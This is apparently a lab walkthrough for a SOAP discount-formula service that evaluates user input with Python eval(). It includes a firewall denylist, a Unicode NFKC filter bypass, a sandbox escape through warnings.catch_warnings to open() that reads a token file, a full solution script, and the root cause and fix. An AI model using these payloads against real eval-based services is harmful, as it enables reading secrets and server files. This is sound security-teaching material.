# Walkthrough: Rating v2: identifiers the firewall cannot read (SOAP-VH-04)

**Engine:** Python `eval()` on CPython 3.12 (worker `api-vh-rating`) · **Account:** `marcus.lindqvist` ·
**API:** SOAP 1.1, `http://127.0.0.1:8580/soap/v2/RatingService`

The goal is the rating service's node token (32 hexadecimal characters), which only exists in a file on the
service, returned in a discount quote.

| Step | Where | What | Technique |
|---|---|---|---|
| 1 | SOAP | `QuoteDiscountV2` evaluates the deal desk's discount formulas as Python | feature |
| 2 | SOAP | the XML gateway reads the parsed message: SOAP-06's character references are refused | |
| 3 | SOAP | Python normalises identifiers with NFKC: `_＿class_＿` is `__class__` to Python, not to the gateway | |
| 4 | SOAP | from `()` to `warnings.catch_warnings`, its module's builtins and `open()` | expression |

## 1. Formulas are Python

Sign in as `marcus.lindqvist` and copy the key from **My account → API access**. The Developers page lists
RatingService 2.0 (`GetCustomerRating`, `QuoteDiscountV2`) at `/soap/v2/RatingService?wsdl`:

```bash
export KEY=<your key from /account>
curl -s 'http://127.0.0.1:8580/soap/v2/RatingService?wsdl' | grep '<wsdl:documentation>'
```

```
  <wsdl:documentation>NexaFlow RatingService 2.0: customer ratings and deal-desk discount formulas for quoting tools and distributor portals. SOAP 1.1. Authenticate with your NexaFlow API key in the X-API-Key HTTP header. Messages pass the XML gateway, which refuses values that look like code: at most 400 characters.</wsdl:documentation>
      <wsdl:documentation>The rating data discount formulas can use for a customer.</wsdl:documentation>
      <wsdl:documentation>Evaluates a discount formula for a quote. Formulas use subtotal, quantity, customer.segment, customer.region and customer.years, arithmetic, comparisons, x if condition else y, and min, max, round and abs. Example: subtotal * 0.05 if customer.segment == 'Gold' else 0</wsdl:documentation>
```

Every request below is this envelope with a different `<formula>`:

```bash
curl -s http://127.0.0.1:8580/soap/v2/RatingService \
  -H 'Content-Type: text/xml; charset=utf-8' \
  -H 'SOAPAction: "urn:nexaflow:rating:v2#QuoteDiscountV2"' \
  -H "X-API-Key: $KEY" \
  --data-binary @- <<'EOF'
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:q="urn:nexaflow:rating:v2">
  <soap:Body>
    <q:QuoteDiscountV2>
      <customerAccount>KRD-10053</customerAccount>
      <subtotal>12500.00</subtotal>
      <quantity>50</quantity>
      <formula>subtotal * 0.05 if customer.segment == 'Gold' else 0</formula>
    </q:QuoteDiscountV2>
  </soap:Body>
</soap:Envelope>
EOF
```

```xml
<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body><tns:QuoteDiscountV2Response xmlns:tns="urn:nexaflow:rating:v2"><customerAccount>KRD-10053</customerAccount><discount>625.0</discount><numeric>true</numeric><currency>GBP</currency></tns:QuoteDiscountV2Response></soap:Body></soap:Envelope>
```

To try formulas quickly, define `q` to send one and print the status, the firewall rule and the discount or fault:

```bash
q() { out=$(printf '<soap:Envelope xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/" xmlns:q="urn:nexaflow:rating:v2"><soap:Body><q:QuoteDiscountV2><customerAccount>KRD-10053</customerAccount><subtotal>12500.00</subtotal><quantity>50</quantity><formula>%s</formula></q:QuoteDiscountV2></soap:Body></soap:Envelope>' "$1" |
  curl -s -w "\n%{http_code} %header{x-firewall-rule}" http://127.0.0.1:8580/soap/v2/RatingService \
    -H 'Content-Type: text/xml; charset=utf-8' -H 'SOAPAction: "urn:nexaflow:rating:v2#QuoteDiscountV2"' \
    -H "X-API-Key: $KEY" --data-binary @-)
  printf '%s  %s\n' "$(tail -n1 <<<"$out")" "$(grep -o -E '<discount>[^<]*</discount>|<faultstring[^>]*>[^<]*' <<<"$out")"; }
q '[].copy'
q '1+'
```

```
200   <discount>&lt;built-in method copy of list object at 0x7f3e1f391a80&gt;</discount>
500   <faultstring xml:lang="en">Formula error: invalid syntax (line 1)
```

The discount is whatever the expression returns, and errors are Python's: the formula is evaluated with `eval()`.

## 2. A gateway that reads the parsed message

In SOAP-06 a request policy read the raw bytes, so `&#95;&#95;class&#95;&#95;` got through. Version 2 sits behind
an XML gateway that reads the message after it is parsed:

```bash
for f in "().__class__" "()&#46;&#95;&#95;class&#95;&#95;" "<![CDATA[().__class__]]>" "().__CLASS__" \
         "().__class__.__base__.__subclasses__()" "getattr" "OPEN"; do printf '%-45s ' "$f"; q "$f"; done
```

```
().__class__                                  500 RT2-4101  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4101).
()&#46;&#95;&#95;class&#95;&#95;              500 RT2-4101  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4101).
<![CDATA[().__class__]]>                      500 RT2-4101  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4101).
().__CLASS__                                  500 RT2-4101  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4101).
().__class__.__base__.__subclasses__()        500 RT2-4101  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4101).
getattr                                       500 RT2-4106  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4106).
OPEN                                          500 RT2-4103  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4103).
```

The rule set `RT2` refuses `__` (4101), `import`, `open`, `eval`, `exec`, `getattr`, `subclasses`, `globals` and
`builtins` (4102–4109), in any case, anywhere in a value, and values over 400 characters (`RT2-LEN`).

## 3. What Python calls a name

Python normalises identifiers with Unicode NFKC before it looks them up (PEP 3131). U+FF3F FULLWIDTH LOW LINE
`＿` normalises to `_`, and fullwidth letters to ASCII letters:

```bash
python3 -c "import unicodedata as u; print([u.normalize('NFKC', s) for s in ('_＿class_＿', '_＿ｓubclasses_＿', '_＿ｂuiltins_＿')])"
# ['__class__', '__subclasses__', '__builtins__']
```

An identifier must start with a letter or an ASCII underscore, so the first character stays ASCII and the second
one is fullwidth:

```bash
for f in "().＿＿class＿＿" "()._＿class_＿" "()._＿class_＿._＿base_＿"; do printf '%s\n    ' "$f"; q "$f"; done
```

```
().＿＿class＿＿
    500   <faultstring xml:lang="en">Formula error: invalid character '＿' (U+FF3F) (line 1)
()._＿class_＿
    200   <discount>&lt;class 'tuple'&gt;</discount>
()._＿class_＿._＿base_＿
    200   <discount>&lt;class 'object'&gt;</discount>
```

`_＿class_＿` contains no `__` for the gateway, and it is `__class__` for Python. The gateway does not normalise,
so its other words still match inside a normalised name, unless one of their letters is fullwidth too:

```bash
for f in "()._＿class_＿._＿base_＿._＿subclasses_＿()" "()._＿builtins_＿" "'open'"; do printf '%-50s ' "$f"; q "$f"; done
```

```
()._＿class_＿._＿base_＿._＿subclasses_＿()             500 RT2-4107  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4107).
()._＿builtins_＿                                    500 RT2-4109  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4109).
'open'                                             500 RT2-4103  <faultstring xml:lang="en">The request was blocked by the XML firewall (rule RT2-4103).
```

`_＿ｓubclasses_＿` and `_＿ｂuiltins_＿` pass. Strings are not normalised, so `'open'` is built as `'op'+'en'`.

## 4. From a tuple to the token file

The formula runs with an empty `__builtins__`, so `open` is not a name, but every object leads to `object` and
all its loaded subclasses. `warnings.catch_warnings` instances keep a reference to the `warnings` module, whose
`__builtins__` is the real builtins dictionary:

```bash
q "[c for c in ()._＿class_＿._＿base_＿._＿ｓubclasses_＿() if c._＿name_＿ == 'catch_warnings']"
q "[c for c in ()._＿class_＿._＿base_＿._＿ｓubclasses_＿() if c._＿name_＿ == 'catch_warnings'][0]()._module._＿ｂuiltins_＿['op'+'en']('/srv/worker/secrets/node-token').read()"
```

```
200   <discount>[&lt;class 'warnings.catch_warnings'&gt;]</discount>
200   <discount>'91e182f6d7e0444d6f5ff01909a1b428'</discount>
```

The discount is the node token, and the lab page reports *The rendering node's private token was read and
returned by rating.quote_v2*. The token changes with every reset. (`len` is not available either: `len(…)`
answers *Formula error: NameError: name 'len' is not defined*.)

## 5. Source to sink

1. `services/web/nexaflow/soap/__init__.py`, `_call()` (line 223): after `parse()`, `service.firewall.screen(…)`
   (line 241) runs `RATING_FIREWALL = MessageRules("RT2", 8192, 400, normalise=False, …)` (`soap/v2.py`,
   line 222; `MessageRules.screen()`, `soap/firewall.py`, line 52) on every parsed value: character references and
   CDATA are already decoded, but the text is compared as it is, without NFKC.
2. `quote_discount_v2()` (`soap/v2.py`, line 204) calls `workers.call("rating.quote_v2", …)` with the formula and
   the quote (subtotal, quantity, the customer's segment, region and years).
3. Sink: `services/worker-python/nexaflow_worker/labs/api_vh_rating.py`, `vulnerable_quote()` (region
   `vulnerable`, lines 27–43):

   ```python
   code = compile(formula, "<formula>", "eval")
   value = eval(code, dict(FORMULA_GLOBALS), names)  # noqa: S307 - SINK (no builtins is not a sandbox)
   ```

   `FORMULA_GLOBALS` (from `api_soap_rating.py`) is `{"__builtins__": {}, "min": min, "max": max, "round": round, "abs": abs}`. `compile()`
   normalises every identifier with NFKC.

## 6. Why it works

The root cause is `eval()` on a user formula: an empty `__builtins__` is not a sandbox, because every object still
leads to the interpreter's classes and modules. The gateway tries to make that safe by refusing spellings, after
learning from SOAP-06 to read the decoded message. But the interpreter does not compare names as text: it
normalises them first, so `__class__` has many spellings the gateway cannot see. A filter only works if it reads
exactly what the consumer reads, and a denylist for a programming language never does.

## 7. The fix

On the patched build the probe of step 3 is refused by the service itself, while ordinary formulas still work:

```bash
for f in "()._＿class_＿" "subtotal * 0.05 if customer.segment == 'Gold' else 0"; do printf '%s\n    ' "$f"; q "$f"; done
```

```
()._＿class_＿
    500   <faultstring xml:lang="en">The formula is not valid: unsupported expression.
subtotal * 0.05 if customer.segment == 'Gold' else 0
    200   <discount>625.0</discount>
```

`secure_quote()` (region `secure`, lines 46–56) parses the formula with `ast` and evaluates it with
`DiscountFormula` (shared with SOAP-06, `api_soap_rating.py`), an interpreter that allows only numbers, strings, the quote's names, arithmetic, comparisons,
`and`/`or`/`not`, conditional expressions and `min`, `max`, `round` and `abs`; attribute access other than `customer.segment`,
`customer.region` and `customer.years` is refused. No spelling of a name reaches an object's internals, and the
gateway in front no longer matters.

## 8. The solution script

```bash
python3 solution.py --app http://127.0.0.1:8580
```

```
[0] signed in as marcus.lindqvist; API key nfk_6861…
[1] subtotal * 0.05 if customer.segment == 'Gold' else 0 -> 625.0
[2] ().__class__: HTTP 500, rule RT2-4101
[2] ()&#46;&#95;&#95;class&#95;&#95;: HTTP 500, rule RT2-4101
[3] ()._＿class_＿ -> <class 'tuple'>
[4] [c for c in ()._＿class_＿._＿base_＿._＿ｓubclasses_＿() if c._＿name_＿ == 'catch_warnings'][0]()._module._＿ｂuiltins_＿['op'+'en']('/srv/worker/secrets/node-token').read()
    -> '91e182f6d7e0444d6f5ff01909a1b428'
OBJECTIVE: the rating service's node token is 91e182f6d7e0444d6f5ff01909a1b428
```

It takes about a quarter of a second. On the patched build it stops with `BLOCKED at step 3: ()._＿class_＿ was not
evaluated as ().__class__ (500: The formula is not valid: unsupported expression.)` and exits with status 1.

The full script (`solution.py`, Python 3 standard library only):

```python
#!/usr/bin/env python3
"""SOAP-VH-04 Rating v2: identifiers the firewall cannot read. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580

RatingService v2 evaluates discount formulas with eval() and no builtins, behind an XML gateway that reads the
parsed message (so the character references of SOAP-06 are decoded before its rules run) and refuses __,
import, open, eval, exec, getattr, subclasses, globals and builtins. Python normalises identifiers with NFKC
before it looks them up (PEP 3131): an ASCII underscore followed by U+FF3F FULLWIDTH LOW LINE is a double
underscore to Python and not to the gateway, and fullwidth letters break up the refused words. Strings are not
normalised, so 'open' is built as 'op'+'en'.
Python 3 standard library only. Exit status 0: the node token was returned; 1: a step was blocked (the patched
build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET

SERVICE = "/soap/v2/RatingService"
NS = "urn:nexaflow:rating:v2"
SOAP_ENV = "http://schemas.xmlsoap.org/soap/envelope/"
ACCOUNT = "KRD-10053"
TOKEN_FILE = "/srv/worker/secrets/node-token"
TOKEN_RE = re.compile(r"\b[0-9a-f]{32}\b")
REFUSED = ("__", "import", "open", "eval", "exec", "getattr", "subclasses", "globals", "builtins")
U = "_＿"                                               # "_＿": NFKC turns it into "__"


def ident(name: str) -> str:
    """A dunder name the gateway cannot read: _＿name_＿, with its first letter fullwidth when needed."""
    if any(word in name for word in REFUSED):
        name = chr(ord(name[0]) + 0xFEE0) + name[1:]       # a -> ａ (U+FF41), also normalised by NFKC
    return f"{U}{name}{U}"


# ().__class__.__base__.__subclasses__() -> warnings.catch_warnings -> its module's builtins -> open()
ESCAPE = (f"[c for c in ().{ident('class')}.{ident('base')}.{ident('subclasses')}() "
          f"if c.{ident('name')} == 'catch_warnings'][0]()._module.{ident('builtins')}"
          f"['op'+'en']('{TOKEN_FILE}').read()")


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class SoapAnswer:
    """A SOAP response: the element in the Body, or its fault."""

    def __init__(self, status: int, headers, raw: bytes):
        self.status, self.headers, self.raw = status, headers, raw
        self.text = raw.decode("utf-8", "replace")
        try:
            body = ET.fromstring(raw).find(f"{{{SOAP_ENV}}}Body")
            self.element = body[0] if body is not None and len(body) else None
        except ET.ParseError:
            self.element = None

    @property
    def fault(self) -> str | None:
        if self.element is not None and self.element.tag == f"{{{SOAP_ENV}}}Fault":
            return self.element.findtext("faultstring") or ""
        return None

    def value(self, name: str) -> str | None:
        return None if self.element is None or self.fault is not None else self.element.findtext(name)


class NexaFlow:
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for SOAP."""

    def __init__(self, app: str, user: str, password: str):
        self.base = app.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        page = self.page("/login")
        token = re.search(r'name="csrf_token" value="([^"]+)"', page).group(1)
        data = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": html.unescape(token)}).encode()
        self.opener.open(self.base + "/login", data, timeout=60).read()
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"step 0: could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def soap(self, op: str, body: str) -> SoapAnswer:
        data = (f'<?xml version="1.0" encoding="utf-8"?>\n<soap:Envelope xmlns:soap="{SOAP_ENV}">'
                f"<soap:Body>{body}</soap:Body></soap:Envelope>").encode("utf-8")
        req = urllib.request.Request(self.base + SERVICE, data=data, method="POST", headers={
            "X-API-Key": self.key, "Content-Type": "text/xml; charset=utf-8", "SOAPAction": f'"{NS}#{op}"'})
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return SoapAnswer(resp.status, resp.headers, resp.read())
        except urllib.error.HTTPError as err:
            return SoapAnswer(err.code, err.headers, err.read())


def quote(nf: NexaFlow, formula_xml: str) -> SoapAnswer:
    """QuoteDiscountV2; formula_xml is already XML text (escaped, or with character references)."""
    return nf.soap("QuoteDiscountV2", f'<q:QuoteDiscountV2 xmlns:q="{NS}"><customerAccount>{ACCOUNT}</customerAccount>'
                                      f"<subtotal>12500.00</subtotal><quantity>50</quantity>"
                                      f"<formula>{formula_xml}</formula></q:QuoteDiscountV2>")


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. An ordinary formula.
    legit = quote(nf, html.escape("subtotal * 0.05 if customer.segment == 'Gold' else 0", quote=False))
    if legit.fault is not None:
        raise Blocked(f"step 1: QuoteDiscountV2 failed ({legit.status}: {legit.fault})")
    print(f"[1] subtotal * 0.05 if customer.segment == 'Gold' else 0 -> {legit.value('discount')}")

    # 2. The gateway reads the parsed message: character references are decoded before the rules run.
    for formula in ("().__class__", "()&#46;&#95;&#95;class&#95;&#95;"):
        r = quote(nf, formula)
        print(f"[2] {formula}: HTTP {r.status}, rule {r.headers.get('X-Firewall-Rule')}")

    # 3. Python normalises identifiers: _＿class_＿ is __class__ to eval(), not to the gateway.
    probe = f"().{ident('class')}"
    r = quote(nf, html.escape(probe, quote=False))
    if r.fault is not None or "tuple" not in (r.value("discount") or ""):
        raise Blocked(f"step 3: {probe} was not evaluated as ().__class__ ({r.status}: {r.fault})")
    print(f"[3] {probe} -> {r.value('discount')}")

    # 4. The object graph, written the same way.
    assert not any(word in ESCAPE.lower() for word in REFUSED) and len(ESCAPE) <= 400
    r = quote(nf, html.escape(ESCAPE, quote=False))
    token = TOKEN_RE.search(r.value("discount") or "") if r.fault is None else None
    if not token:
        raise Blocked(f"step 4: the formula did not reach the node token ({r.status}: {r.fault})")
    print(f"[4] {ESCAPE}\n    -> {r.value('discount')}")
    return token.group(0)


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--user", default="marcus.lindqvist")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        token = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the rating service's node token is {token}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
```
